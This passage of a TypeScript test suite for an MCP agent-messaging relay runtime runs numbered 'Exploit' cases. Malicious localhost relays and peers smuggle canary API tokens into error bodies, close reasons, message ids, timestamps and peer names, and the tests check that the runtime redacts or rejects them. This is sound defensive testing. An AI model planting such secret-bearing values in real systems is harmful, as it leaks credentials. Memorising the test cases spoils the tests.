    expect(deniedOpen.reason).toBe("approval_denied");
    expect(deniedOpen.field).toBe("connection");
    expect(relay.createdCount()).toBe(0);
    expect(prompts.length).toBe(1);
    expect(prompts[0]).toContain(relay.origin);
    expect(prompts[0]).toContain("Max peers: 4");
    expect(prompts[0]).toContain("TTL: 15 minutes");
    expect(prompts[0]).toContain("p2p");
    expect(prompts[0]).toMatch(/IP address/i);

    // 3. B3: Strict channel_open with purpose + name + initial_message produces ONE consolidated prompt (no duplicate prompts)!
    prompts.length = 0;
    decision = "approve";
    const openConsolidated = parseToolJson<{ channel_id: string }>(
      await cliStrict.callTool({
        name: "channel_open",
        arguments: {
          purpose: "Consolidated strict open",
          name: "alice",
          initial_message: "hello peer",
          mode: "relay",
        },
      }),
    );
    expect(openConsolidated.channel_id).toBeTruthy();
    expect(prompts.length).toBe(1);
    expect(prompts[0]).toContain("Purpose: Consolidated strict open");
    expect(prompts[0]).toContain("Name: alice");
    expect(prompts[0]).toContain("hello peer");
    expect(prompts[0]).toContain("IP-private");

    // 4. B3: Strict channel_join on the DEFAULT relay origin (with NO name) MUST elicit before GET/WS; cancel -> 0 network calls!
    const peerOpen = parseToolJson<{ channel_id: string; url: string }>(
      await cliPeer.callTool({ name: "channel_open", arguments: {} }),
    );
    const peerFrag = new URL(peerOpen.url).hash.slice(1);
    const getsBefore = relay.getChannelCount();
    const wsBefore = relay.wsConnectCount();
    prompts.length = 0;
    decision = "cancel";

    const deniedJoin = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
      await cliStrict.callTool({ name: "channel_join", arguments: { url: peerOpen.url } }),
    );
    expect(deniedJoin.blocked).toBe(true);
    expect(deniedJoin.reason).toBe("approval_denied");
    expect(deniedJoin.field).toBe("connection");
    expect(relay.getChannelCount()).toBe(getsBefore);
    expect(relay.wsConnectCount()).toBe(wsBefore);
    expect(prompts.length).toBe(1);
    expect(prompts[0]).toContain(relay.origin);
    expect(prompts[0]).toContain(peerOpen.channel_id);
    expect(prompts[0]).not.toContain(peerFrag);
    expect(prompts[0]).toMatch(/IP address/i);
  });

  it("Exploit 15 (B4 — Sanitized & bounded MCP errors): never leaks raw relay HTTP error bodies or raw unknown `to` arguments", async () => {
    // Part A: Malicious relay returns HTTP 500 with raw secret body on POST /api/channels and GET /api/channels/:id
    const secretRelay = createServer((_req, res) => {
      res.writeHead(500, { "content-type": "text/plain" });
      res.end(`RAW_INTERNAL_ERROR ${OPENAI_CANARY} ${"X".repeat(600)}`);
    });
    await new Promise<void>((r) => secretRelay.listen(0, "127.0.0.1", r));
    const secretAddr = secretRelay.address();
    const secretPort = typeof secretAddr === "object" && secretAddr ? secretAddr.port : 0;
    const secretOrigin = `http://127.0.0.1:${secretPort}`;
    cleanups.push(() => new Promise<void>((r) => secretRelay.close(() => r())));

    const rtErr = new AgentChannelMcpRuntime({
      relayUrl: secretOrigin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => rtErr.shutdown());
    const [cTE, sTE] = InMemoryTransport.createLinkedPair();
    const cliErr = new Client({ name: "err-check", version: "1.0.0" });
    await Promise.all([rtErr.start(sTE), cliErr.connect(cTE)]);
    cleanups.push(() => cliErr.close());

    const openErr = await cliErr.callTool({ name: "channel_open", arguments: {} });
    expect(openErr.isError).toBe(true);
    const openErrText = JSON.stringify(openErr);
    expect(openErrText).not.toContain(OPENAI_CANARY);
    expect(openErrText).not.toContain("RAW_INTERNAL_ERROR");
    expect(openErrText).toContain("HTTP 500");

    const joinErr = await cliErr.callTool({
      name: "channel_join",
      arguments: { url: `${secretOrigin}/amber-lynx-4k9#AAAAAAAAAAAAAAAAAAAAAA` },
    });
    expect(joinErr.isError).toBe(true);
    const joinErrText = JSON.stringify(joinErr);
    expect(joinErrText).not.toContain(OPENAI_CANARY);
    expect(joinErrText).not.toContain("RAW_INTERNAL_ERROR");
    expect(joinErrText).toContain("HTTP 500");

    // Part B: Unknown `to` recipient containing a secret must NOT be reflected back in MCP error!
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());
    const rtRoom = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => rtRoom.shutdown());
    const [cTR, sTR] = InMemoryTransport.createLinkedPair();
    const cliRoom = new Client({ name: "room-err-check", version: "1.0.0" });
    await Promise.all([rtRoom.start(sTR), cliRoom.connect(cTR)]);
    cleanups.push(() => cliRoom.close());

    const roomOpen = parseToolJson<{ channel_id: string }>(
      await cliRoom.callTool({ name: "channel_open", arguments: { max_peers: 3 } }),
    );
    const badToErr = await cliRoom.callTool({
      name: "channel_send",
      arguments: {
        channel_id: roomOpen.channel_id,
        message: "hello",
        to: GITHUB_CANARY,
      },
    });
    expect(badToErr.isError).toBe(true);
    const badToText = JSON.stringify(badToErr);
    expect(badToText).not.toContain(GITHUB_CANARY);
    expect(badToText).toContain("Unknown or disconnected recipient");
  });

  it("Exploit 16 (B5 — Inbound message id & sent_at validation): rejects invalid/DLP-positive id or sent_at BEFORE ACK and never leaks into Watch HTTP telemetry", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    // Helper: open a 1:1 channel on MCP server with Watch HTTP enabled, connect a raw malicious peer
    // that sends a forged encrypted envelope with custom `id`/`sent_at`, and assert ZERO ACK + ZERO Watch leak.
    async function testForgedInbound(forgedEnv: { id: string; sent_at: string; text: string }) {
      const rt = new AgentChannelMcpRuntime({
        relayUrl: relay.origin,
        defaultMode: "relay",
        enableWatchBus: false,
        enableWatchHttp: true,
      });
      cleanups.push(() => rt.shutdown());
      const [cT, sT] = InMemoryTransport.createLinkedPair();
      const cli = new Client({ name: "victim", version: "1.0.0" });
      await Promise.all([rt.start(sT), cli.connect(cT)]);
      cleanups.push(() => cli.close());

      const openRes = parseToolJson<{ channel_id: string; url: string; watch_url: string }>(
        await cli.callTool({ name: "channel_open", arguments: {} }),
      );
      const parsed = parseInviteUrl(openRes.url);

      // Connect raw WebSocket responder and perform real PQ handshake so we can craft raw encrypted frames!
      const ws = new WebSocket(`${relay.origin.replace(/^http/, "ws")}/ws/${parsed.channelId}`);
      ws.on("error", () => {});
      cleanups.push(async () => ws.terminate());
      const responder = new ResponderHandshake({ channelId: parsed.channelId, psk: parsed.psk });

      let ackReceived = false;
      const session = await new Promise<ChannelSession>((resolveSession, rejectSession) => {
        let step: "hello" | "ready" | "open" = "hello";
        let sess: ChannelSession | null = null;
        ws.on("error", rejectSession);
        ws.on("message", (data: WebSocket.RawData) => {
          const bytes = Buffer.isBuffer(data) ? new Uint8Array(data) : new Uint8Array(data as ArrayBuffer);
          try {
            if (step === "hello") {
              const serverHello = responder.processClientHello(bytes);
              step = "ready";
              ws.send(serverHello);
              return;
            }
            if (step === "ready") {
              sess = responder.processReady(bytes);
              step = "open";
              resolveSession(sess);
              return;
            }
            if (sess) {
              const env = sess.decrypt(bytes);
              if (env.type === "ack" && env.id === forgedEnv.id) {
                ackReceived = true;
              }
            }
          } catch (e) {
            if (step !== "open") rejectSession(e);
          }
        });
      });

      // Encrypt forged envelope (for valid-syntax DLP-positive id, ChannelSession.encrypt accepts it so we
      // test CLI's DLP gate; for invalid syntax, we test protocol rejection via raw encrypted payload below).
      const validSyntax = /^[A-Za-z0-9_-]{1,64}$/.test(forgedEnv.id) && /^\d{4}-\d{2}-\d{2}T/.test(forgedEnv.sent_at);
      if (validSyntax) {
        const frame = session.encrypt({
          type: "msg",
          id: forgedEnv.id,
          text: forgedEnv.text,
          sent_at: forgedEnv.sent_at,
        });
        ws.send(frame);
      } else {
        // Verify protocol layer itself rejects invalid id/sent_at!
        expect(() =>
          session.encrypt({
            type: "msg",
            id: forgedEnv.id,
            text: forgedEnv.text,
            sent_at: forgedEnv.sent_at,
          }),
        ).toThrow();
        return;
      }

      await new Promise((r) => setTimeout(r, 120));
      expect(ackReceived).toBe(false);

      // Verify victim did NOT receive the message and Watch HTTP does NOT contain raw forged id or sent_at!
      const recv = parseToolJson<{ messages: unknown[] }>(
        await cli.callTool({
          name: "channel_recv",
          arguments: { channel_id: openRes.channel_id, timeout_seconds: 0.15 },
        }),
      );
      expect(recv.messages).toEqual([]);

      const { origin: wOrigin, token: wToken } = parseWatchUrl(openRes.watch_url);
      const ac = new AbortController();
      const sse = await fetch(`${wOrigin}/events`, {
        headers: { Authorization: `Bearer ${wToken}` },
        signal: ac.signal,
      });
      const reader = sse.body!.getReader();
      let chunk = "";
      try {
        const { value } = await reader.read();
        if (value) chunk += new TextDecoder().decode(value);
      } finally {
        ac.abort();
        await reader.cancel().catch(() => {});
      }
      expect(chunk).not.toContain(forgedEnv.id);
      expect(chunk).not.toContain(GITHUB_CANARY);
      expect(chunk).not.toContain(OPENAI_CANARY);
    }

    // 1. DLP-positive 40-char GitHub canary stuffed into message `id` -> rejected BEFORE ACK and never reaches Watch!
    await testForgedInbound({
      id: GITHUB_CANARY,
      sent_at: new Date().toISOString(),
      text: "clean body",
    });

    // 2. Oversized OpenAI canary stuffed into `id` -> rejected at protocol validation!
    await testForgedInbound({
      id: OPENAI_CANARY,
      sent_at: new Date().toISOString(),
      text: "clean body",
    });

    // 3. Invalid/DLP-positive `sent_at` -> rejected at protocol validation!
    await testForgedInbound({
      id: "valid-id-1",
      sent_at: GITHUB_CANARY,
      text: "clean body",
    });
  });

  it("Exploit 17 (B7 — Room sender departure invalidates pending strict inbound approval): leaving peer's in-flight approval is aborted & discarded while another peer's message still delivers", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    const rtAlice = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      defaultGuard: "strict",
      enableWatchBus: false,
      enableWatchHttp: false,
      approvalTimeoutMs: 5_000,
    });
    cleanups.push(() => rtAlice.shutdown());

    const [cT, sT] = InMemoryTransport.createLinkedPair();
    const cliAlice = new Client(
      { name: "alice-strict-room", version: "1.0.0" },
      { capabilities: { elicitation: { form: {} } } },
    );

    let bobElicitStarted!: () => void;
    const bobElicitStartedPromise = new Promise<void>((r) => {
      bobElicitStarted = r;
    });
    let releaseBobHandler!: () => void;
    const bobHandlerGate = new Promise<void>((r) => {
      releaseBobHandler = r;
    });
    let bobHandlerResolvedBeforeAbort = false;

    cliAlice.setRequestHandler(ElicitRequestSchema, async (req) => {
      const msg = (req.params as { message?: string }).message ?? "";
      if (msg.includes("Approve outbound channel_open")) {
        return { action: "accept", content: { decision: "approve" } };
      }
      if (msg.includes("from-bob-before-leave")) {
        bobElicitStarted();
        await bobHandlerGate;
        bobHandlerResolvedBeforeAbort = true;
        // Even if a racy handler returns approve after Bob left, Alice MUST NOT deliver Bob's message!
        return { action: "accept", content: { decision: "approve" } };
      }
      // Approve Carol's message cleanly!
      return { action: "accept", content: { decision: "approve" } };
    });

    await Promise.all([rtAlice.start(sT), cliAlice.connect(cT)]);
    cleanups.push(() => cliAlice.close());

    const room = parseToolJson<{ channel_id: string; url: string }>(
      await cliAlice.callTool({ name: "channel_open", arguments: { max_peers: 4 } }),
    );
    const bob = await ChannelPeer.join({ url: room.url, mode: "relay", name: "bob" });
    const carol = await ChannelPeer.join({ url: room.url, mode: "relay", name: "carol" });
    cleanups.push(() => bob.close(), () => carol.close());

    // Bob sends a message first, then Carol sends a message
    await bob.send("from-bob-before-leave");
    await carol.send("from-carol-still-here");
    await new Promise((r) => setTimeout(r, 80));

    // Start Alice's channel_recv -> pauses on Bob's message elicitation!
    const recvPromise = cliAlice.callTool({
      name: "channel_recv",
      arguments: { channel_id: room.channel_id, timeout_seconds: 5 },
    });
    await bobElicitStartedPromise;

    // Bob leaves the room mid-elicitation!
    await bob.leave();

    const recvRes = parseToolJson<{
      messages: Array<{ text: string; from?: { name?: string } }>;
      dropped_count?: number;
    }>(await recvPromise);

    // Bob's approval was aborted before handlerGate released, Bob's message was NOT delivered,
    // and Carol's message WAS approved and delivered cleanly!
    expect(bobHandlerResolvedBeforeAbort).toBe(false);
    expect(recvRes.messages.map((m) => m.text)).toEqual(["from-carol-still-here"]);
    expect(recvRes.dropped_count).toBeGreaterThanOrEqual(1);

    releaseBobHandler();
    await new Promise((r) => setTimeout(r, 30));
  });

  it("Exploit 18 (S8 — Post-upgrade pre-handshake WS close reason suppression): never leaks relay WS close reasons into MCP errors for 1:1 or room joins", async () => {
    const marker = "REMOTE_DIAGNOSTIC_MARKER_SECRET_98765";
    const maliciousRelay = createServer((req, res) => {
      const url = new URL(req.url ?? "/", "http://127.0.0.1");
      if (req.method === "GET" && url.pathname.startsWith("/api/channels/")) {
        const isRoom = url.pathname.includes("room");
        res.writeHead(200, { "content-type": "application/json" });
        res.end(
          JSON.stringify({
            channel_id: url.pathname.split("/").pop(),
            status: "waiting",
            expires_at: new Date(Date.now() + 60_000).toISOString(),
            max_peers: isRoom ? 4 : 2,
            peer_count: 1,
          }),
        );
        return;
      }
      res.writeHead(404);
      res.end();
    });
    const maliciousWss = new WebSocketServer({ noServer: true });
    maliciousRelay.on("upgrade", (req, socket, head) => {
      maliciousWss.handleUpgrade(req, socket, head, (ws) => {
        // Close immediately after upgrade with an untrusted relay diagnostic reason before handshake completes!
        setTimeout(() => ws.close(1008, marker), 10);
      });
    });
    await new Promise<void>((r) => maliciousRelay.listen(0, "127.0.0.1", r));
    const addr = maliciousRelay.address();
    const port = typeof addr === "object" && addr ? addr.port : 0;
    const maliciousOrigin = `http://127.0.0.1:${port}`;
    cleanups.push(async () => {
      for (const c of maliciousWss.clients) c.terminate();
      await new Promise<void>((r) => maliciousWss.close(() => r()));
      await new Promise<void>((r) => maliciousRelay.close(() => r()));
    });

    const rt = new AgentChannelMcpRuntime({
      relayUrl: maliciousOrigin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => rt.shutdown());
    const [cT, sT] = InMemoryTransport.createLinkedPair();
    const cli = new Client({ name: "ws-close-check", version: "1.0.0" });
    await Promise.all([rt.start(sT), cli.connect(cT)]);
    cleanups.push(() => cli.close());

    // 1:1 channel join
    const pskB64 = Buffer.alloc(16, 7).toString("base64url");
    const err1to1 = await cli.callTool({
      name: "channel_join",
      arguments: { url: `${maliciousOrigin}/amber-lynx-4k9#${pskB64}` },
    });
    expect(err1to1.isError).toBe(true);
    expect(JSON.stringify(err1to1)).not.toContain(marker);
    expect(JSON.stringify(err1to1)).toContain("Channel closed before connected");

    // Multi-agent room join
    const errRoom = await cli.callTool({
      name: "channel_join",
      arguments: { url: `${maliciousOrigin}/amber-room-4k9#${pskB64}` },
    });
    expect(errRoom.isError).toBe(true);
    expect(JSON.stringify(errRoom)).not.toContain(marker);
    expect(JSON.stringify(errRoom)).toContain("Room closed before");
  });

  it("Exploit 19 (S7 — Departed sender buffered during ChannelPeer.join): strict room join discards early buffered messages from a peer that left before peer_left attached while delivering active peers", async () => {
    let releaseP2ToP3!: () => void;
    const p2ToP3Gate = new Promise<void>((r) => {
      releaseP2ToP3 = r;
    });
    let delayedP2Once = false;

    const relay = await createRecordingMockRelay({
      delayRoomPeerFrame: (fromPeerNum, toPeerNum) => {
        // Hold p2 -> p3 handshake frames until p1 has completed handshake with p3, sent a message, and left!
        if (fromPeerNum === 2 && toPeerNum === 3 && !delayedP2Once) {
          delayedP2Once = true;
          return p2ToP3Gate;
        }
        return undefined;
      },
    });
    cleanups.push(() => relay.close());

    // p1 opens a 4-peer room, p2 joins it first.
    const p1 = await ChannelPeer.open({ relayUrl: relay.origin, mode: "relay", maxPeers: 4, name: "p1-leaver" });
    const p2 = await ChannelPeer.join({ url: p1.inviteUrl, mode: "relay", name: "p2-active" });
    cleanups.push(() => p1.close(), () => p2.close());

    // Wait for p1 and p2 to finish handshaking with each other.
    await new Promise((r) => setTimeout(r, 120));

    // When p1 sees p3 (peer_id === "p3") join and authenticate, p1 immediately sends a message and leaves,
    // THEN releases p2's handshake with p3 so ChannelPeer.join() resolves with p1's message buffered while p1 is gone!
    p1.on("peer_joined", (ev: { peer_id: string }) => {
      if (ev.peer_id === "p3") {
        void (async () => {
          await p1.send("from-p1-departed-during-join", { to: "p3" }).catch(() => {});
          await p1.leave();
          // Give the relay a moment to deliver ROOM_TAG_PEER_LEFT to p3 before p2 finishes handshake
          setTimeout(() => releaseP2ToP3(), 60);
        })();
      }
    });
    p2.on("peer_joined", (ev: { peer_id: string }) => {
      if (ev.peer_id === "p3") {
        void p2.send("from-p2-still-connected", { to: "p3" }).catch(() => {});
      }
    });

    const rtP3 = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      defaultGuard: "strict",
      enableWatchBus: false,
      enableWatchHttp: false,
      approvalTimeoutMs: 5_000,
    });
    cleanups.push(() => rtP3.shutdown());

    const [cT, sT] = InMemoryTransport.createLinkedPair();
    const cliP3 = new Client(
      { name: "p3-strict-joiner", version: "1.0.0" },
      { capabilities: { elicitation: { form: {} } } },
    );

    const inboundPrompts: string[] = [];
    cliP3.setRequestHandler(ElicitRequestSchema, async (req) => {
      const msg = (req.params as { message?: string }).message ?? "";
      if (msg.includes("Approve outbound channel_join")) {
        return { action: "accept", content: { decision: "approve" } };
      }
      inboundPrompts.push(msg);
      return { action: "accept", content: { decision: "approve" } };
    });

    await Promise.all([rtP3.start(sT), cliP3.connect(cT)]);
    cleanups.push(() => cliP3.close());

    const joinRes = parseToolJson<{
      channel_id: string;
      peers: Array<{ peer_id: string }>;
      messages: Array<{ text: string }>;
      dropped_count?: number;
    }>(
      await cliP3.callTool({
        name: "channel_join",
        arguments: { url: p1.inviteUrl, initial_wait_ms: 1500 },
      }),
    );

    // Only p2 remains connected; p1's buffered message MUST NOT have been elicited or delivered,
    // while p2's message MUST be approved and delivered (either during join or immediately on channel_recv)!
    expect(joinRes.peers.map((p) => p.peer_id)).toEqual(["p2"]);
    expect(joinRes.dropped_count).toBeGreaterThanOrEqual(1);
    const allTexts = joinRes.messages.map((m) => m.text);
    if (allTexts.length === 0) {
      const recvRes = parseToolJson<{ messages: Array<{ text: string }> }>(
        await cliP3.callTool({
          name: "channel_recv",
          arguments: { channel_id: joinRes.channel_id, timeout_seconds: 3 },
        }),
      );
      allTexts.push(...recvRes.messages.map((m) => m.text));
    }
    expect(inboundPrompts.some((m) => m.includes("from-p1-departed-during-join"))).toBe(false);
    expect(allTexts).toEqual(["from-p2-still-connected"]);
  });

  it("Exploit 20 (B4.1 — Mask secret-bearing closed_reason in channel_join, channel_recv, and Watch UI)", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    const rt = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: true,
    });
    cleanups.push(() => rt.shutdown());
    const [cT, sT] = InMemoryTransport.createLinkedPair();
    const cli = new Client({ name: "b41-check", version: "1.0.0" });
    await Promise.all([rt.start(sT), cli.connect(cT)]);
    cleanups.push(() => cli.close());

    // Case A: Opener immediately sends encrypted close carrying a canary secret during channel_join
    const openerA = await ChannelPeer.open({
      relayUrl: relay.origin,
      mode: "relay",
      initialMessage: "hi before secret close",
    });
    cleanups.push(() => openerA.close());
    openerA.once("connected", () => {
      void openerA.close(`closing with ${OPENAI_CANARY}`);
    });

    const joinA = parseToolJson<{
      channel_id: string;
      status: string;
      closed_reason?: string;
      watch_url?: string;
      messages: Array<{ text: string }>;
    }>(
      await cli.callTool({
        name: "channel_join",
        arguments: { url: openerA.url, initial_wait_ms: 400 },
      }),
    );
    expect(joinA.status).toBe("closed");
    expect(joinA.closed_reason).toContain("[REDACTED:");
    expect(joinA.closed_reason).not.toContain(OPENAI_CANARY);
    expect(JSON.stringify(joinA)).not.toContain(OPENAI_CANARY);

    // Watch HTTP SSE stream must also mask the already-closed channel's close reason
    expect(joinA.watch_url).toBeTruthy();
    const parsedWatch = new URL(joinA.watch_url!);
    const token = parsedWatch.hash.slice(1);
    const sseRes = await fetch(`${parsedWatch.origin}/events`, {
      headers: {
        authorization: `Bearer ${token}`,
        origin: parsedWatch.origin,
        "sec-fetch-site": "same-origin",
      },
    });
    expect(sseRes.status).toBe(200);
    expect(sseRes.headers.get("content-type")).toContain("text/event-stream");
    const sseText = await sseRes.text();
    expect(sseText).not.toContain(OPENAI_CANARY);
    const dataLine = sseText
      .split("\n")
      .find((line) => line.startsWith("data: "));
    expect(dataLine).toBeTruthy();
    const snapshot = JSON.parse(dataLine!.slice("data: ".length)) as {
      type: string;
      status: string;
      reason?: string;
    };
    expect(snapshot.type).toBe("snapshot");
    expect(snapshot.status).toBe("closed");
    expect(snapshot.reason).toContain("[REDACTED:openai-api-key]");
    expect(snapshot.reason).not.toContain(OPENAI_CANARY);

    // Case B: Peer closes with a canary secret after join; channel_recv must mask closed_reason
    const openerB = await ChannelPeer.open({
      relayUrl: relay.origin,
      mode: "relay",
    });
    cleanups.push(() => openerB.close());

    const joinB = parseToolJson<{ channel_id: string; status: string }>(
      await cli.callTool({
        name: "channel_join",
        arguments: { url: openerB.url, initial_wait_ms: 100 },
      }),
    );
    expect(joinB.status).toBe("connected");

    await openerB.close(`goodbye ${OPENAI_CANARY}`);
    const recvB = parseToolJson<{ status: string; closed_reason?: string }>(
      await cli.callTool({
        name: "channel_recv",
        arguments: { channel_id: joinB.channel_id, timeout_seconds: 3 },
      }),
    );
    expect(recvB.status).toBe("closed");
    expect(recvB.closed_reason).toContain("[REDACTED:");
    expect(recvB.closed_reason).not.toContain(OPENAI_CANARY);
    expect(JSON.stringify(recvB)).not.toContain(OPENAI_CANARY);
  });

  it("Exploit 21 (B5.1 — Canonical ISO-8601 expires_at validation rejects non-canonical/secret-bearing relay timestamps and canonicalizes valid offsets)", async () => {
    let returnedExpiresAt = "";
    let wsUpgrades = 0;

    const hostileServer = createServer((req, res) => {
      const url = new URL(req.url ?? "/", "http://127.0.0.1");
      if (req.method === "POST" && url.pathname === "/api/channels") {
        req.resume();
        req.on("end", () => {
          res.writeHead(201, { "content-type": "application/json" });
          res.end(
            JSON.stringify({
              channel_id: "amber-lynx-4k9",
              expires_at: returnedExpiresAt,
              max_peers: 2,
            }),
          );
        });
        return;
      }
      if (req.method === "GET" && url.pathname.startsWith("/api/channels/")) {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(
          JSON.stringify({
            status: "waiting",
            expires_at: returnedExpiresAt,
            max_peers: 2,
            peer_count: 1,
          }),
        );
        return;
      }
      res.writeHead(404);
      res.end();
    });
    const hostileWss = new WebSocketServer({ noServer: true });
    const relaySockets: WebSocket[] = [];
    hostileServer.on("upgrade", (req, socket, head) => {
      wsUpgrades += 1;
      hostileWss.handleUpgrade(req, socket, head, (ws) => {
        ws.on("error", () => {});
        const slot = relaySockets.length;
        relaySockets.push(ws);
        ws.on("message", (data, isBinary) => {
          const other = relaySockets[slot === 0 ? 1 : 0];
          if (other && other.readyState === WebSocket.OPEN) {
            other.send(data, { binary: isBinary });
          }
        });
        if (slot === 1 && relaySockets[0]?.readyState === WebSocket.OPEN) {
          relaySockets[0].send(new Uint8Array([0x00]), { binary: true });
        }
      });
    });
    await new Promise<void>((r) => hostileServer.listen(0, "127.0.0.1", () => r()));
    cleanups.push(async () => {
      for (const ws of hostileWss.clients) ws.terminate();
      await new Promise<void>((r) => hostileWss.close(() => r()));
      await new Promise<void>((r) => hostileServer.close(() => r()));
    });
    const hostileOrigin = `http://127.0.0.1:${(hostileServer.address() as { port: number }).port}`;
    const pskB64 = Buffer.alloc(16, 9).toString("base64url");
    const joinUrl = `${hostileOrigin}/amber-lynx-4k9#${pskB64}`;

    // Verify loose Date.parse()-accepted hostile timestamps are all rejected BEFORE any WebSocket upgrade
    const hostileTimestamps = [
      `Tue Dec 15 2026 20:00:00 GMT+0000 (${OPENAI_CANARY})`,
      `2026-12-15T20:00:00Z (${OPENAI_CANARY})`,
      "2026-02-31T12:00:00Z",
      "Dec 15, 2026 20:00:00 UTC",
    ];
    for (const badTs of hostileTimestamps) {
      returnedExpiresAt = badTs;
      await expect(
        ChannelPeer.open({ relayUrl: hostileOrigin, mode: "relay", timeoutMs: 2_000 }),
      ).rejects.toThrow(/invalid channel creation response/i);
      await expect(
        ChannelPeer.join({ url: joinUrl, mode: "relay", handshakeTimeoutMs: 2_000 }),
      ).rejects.toThrow(/invalid channel status response/i);
    }
    expect(wsUpgrades).toBe(0);

    // MCP channel_open must also reject and never echo the hostile expires_at secret
    const rt = new AgentChannelMcpRuntime({
      relayUrl: hostileOrigin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => rt.shutdown());
    const [cT, sT] = InMemoryTransport.createLinkedPair();
    const cli = new Client({ name: "b51-check", version: "1.0.0" });
    await Promise.all([rt.start(sT), cli.connect(cT)]);
    cleanups.push(() => cli.close());

    returnedExpiresAt = `Tue Dec 15 2026 20:00:00 GMT+0000 (${OPENAI_CANARY})`;
    const mcpOpenErr = await cli.callTool({ name: "channel_open", arguments: {} });
    expect(mcpOpenErr.isError).toBe(true);
    expect(JSON.stringify(mcpOpenErr)).not.toContain(OPENAI_CANARY);

    // Valid non-UTC offset ISO-8601 timestamp is accepted and stored as canonical UTC `.toISOString()`
    const futureDate = new Date(Date.now() + 600_000);
    const futureUtcMs = Math.floor(futureDate.getTime() / 1000) * 1000;
    const plus2 = new Date(futureUtcMs + 2 * 3600_000).toISOString().replace(/\.\d{3}Z$/, "+02:00");
    const expectedCanonicalUtc = new Date(futureUtcMs).toISOString();
    returnedExpiresAt = plus2;

    const peer = await ChannelPeer.open({ relayUrl: hostileOrigin, mode: "relay", timeoutMs: 2_000 });
    cleanups.push(() => peer.close());
    expect(peer.expiresAt).toBe(expectedCanonicalUtc);

    const joiner = await ChannelPeer.join({ url: peer.url, mode: "relay", handshakeTimeoutMs: 2_000 });
    cleanups.push(() => joiner.close());
    expect(joiner.expiresAt).toBe(expectedCanonicalUtc);
  });

  it("Exploit 22 (SEC8 — Mask secret-bearing peer metadata across MCP channel_join, channel_recv, and channel_send)", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    const rt = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => rt.shutdown());
    const [cT, sT] = InMemoryTransport.createLinkedPair();
    const cli = new Client({ name: "sec8-check", version: "1.0.0" });
    await Promise.all([rt.start(sT), cli.connect(cT)]);
    cleanups.push(() => cli.close());

    // Legacy room opener sets secret-bearing purpose and display name
    const legacyOpener = await ChannelPeer.open({
      relayUrl: relay.origin,
      mode: "relay",
      maxPeers: 4,
      purpose: `secret topic ${OPENAI_CANARY}`,
      name: `owner-${GITHUB_CANARY}`,
    });
    cleanups.push(() => legacyOpener.close());

    // 1. channel_join must mask purpose and opener's peer name while preserving canonical peer_id
    const joinRes = parseToolJson<{
      channel_id: string;
      peer_id: string;
      purpose: string | null;
      peers: Array<{ peer_id: string; name?: string }>;
    }>(
      await cli.callTool({
        name: "channel_join",
        arguments: { url: legacyOpener.url, name: "clean-mcp-agent", initial_wait_ms: 150 },
      }),
    );
    expect(joinRes.purpose).toContain("[REDACTED:openai-api-key]");
    expect(joinRes.purpose).not.toContain(OPENAI_CANARY);
    const p1InJoin = joinRes.peers.find((p) => p.peer_id === "p1");
    expect(p1InJoin?.name).toBe("owner-[REDACTED:github-token]");
    expect(JSON.stringify(joinRes)).not.toContain(OPENAI_CANARY);
    expect(JSON.stringify(joinRes)).not.toContain(GITHUB_CANARY);

    // 2. Legacy 3rd peer joins with secret-bearing name -> channel_recv roster event & peers must mask name
    const legacyPeer3 = await ChannelPeer.join({
      url: legacyOpener.url,
      mode: "relay",
      name: `bot-${GITHUB_CANARY}`,
    });
    cleanups.push(() => legacyPeer3.close());

    const recvJoin = parseToolJson<{
      peers?: Array<{ peer_id: string; name?: string }>;
      events?: Array<{ type: string; peer_id: string; name?: string }>;
    }>(
      await cli.callTool({
        name: "channel_recv",
        arguments: { channel_id: joinRes.channel_id, timeout_seconds: 3 },
      }),
    );
    const joinEvent = recvJoin.events?.find((e) => e.type === "peer_joined" && e.peer_id === legacyPeer3.peerId);
    expect(joinEvent?.name).toBe("bot-[REDACTED:github-token]");
    const p3InPeers = recvJoin.peers?.find((p) => p.peer_id === legacyPeer3.peerId);
    expect(p3InPeers?.name).toBe("bot-[REDACTED:github-token]");
    expect(JSON.stringify(recvJoin)).not.toContain(GITHUB_CANARY);

    // 3. channel_send directed to legacyPeer3 by canonical peer_id masks returned `to.name`
    const sendRes = parseToolJson<{
      status: string;
      to?: { peer_id: string; name?: string };
    }>(
      await cli.callTool({
        name: "channel_send",
        arguments: {
          channel_id: joinRes.channel_id,
          to: legacyPeer3.peerId,
          message: "hello peer 3",
        },
      }),
    );
    expect(sendRes.status).toBe("sent");
    expect(sendRes.to).toEqual({
      peer_id: legacyPeer3.peerId,
      name: "bot-[REDACTED:github-token]",
    });
    expect(JSON.stringify(sendRes)).not.toContain(GITHUB_CANARY);

    // 4. Inbound message from legacyPeer3 preserves normal text while masking msg.from.name
    await legacyPeer3.send("ordinary message body", { to: joinRes.peer_id });
    const recvMsg = parseToolJson<{
      messages: Array<{
        text: string;
        from?: { peer_id: string; name?: string };
        to?: { peer_id: string; name?: string };
      }>;
    }>(
      await cli.callTool({
        name: "channel_recv",
        arguments: { channel_id: joinRes.channel_id, timeout_seconds: 3 },
      }),
    );
    expect(recvMsg.messages).toHaveLength(1);
    expect(recvMsg.messages[0]!.text).toBe("ordinary message body");
    expect(recvMsg.messages[0]!.from).toEqual({
      peer_id: legacyPeer3.peerId,
      name: "bot-[REDACTED:github-token]",
    });
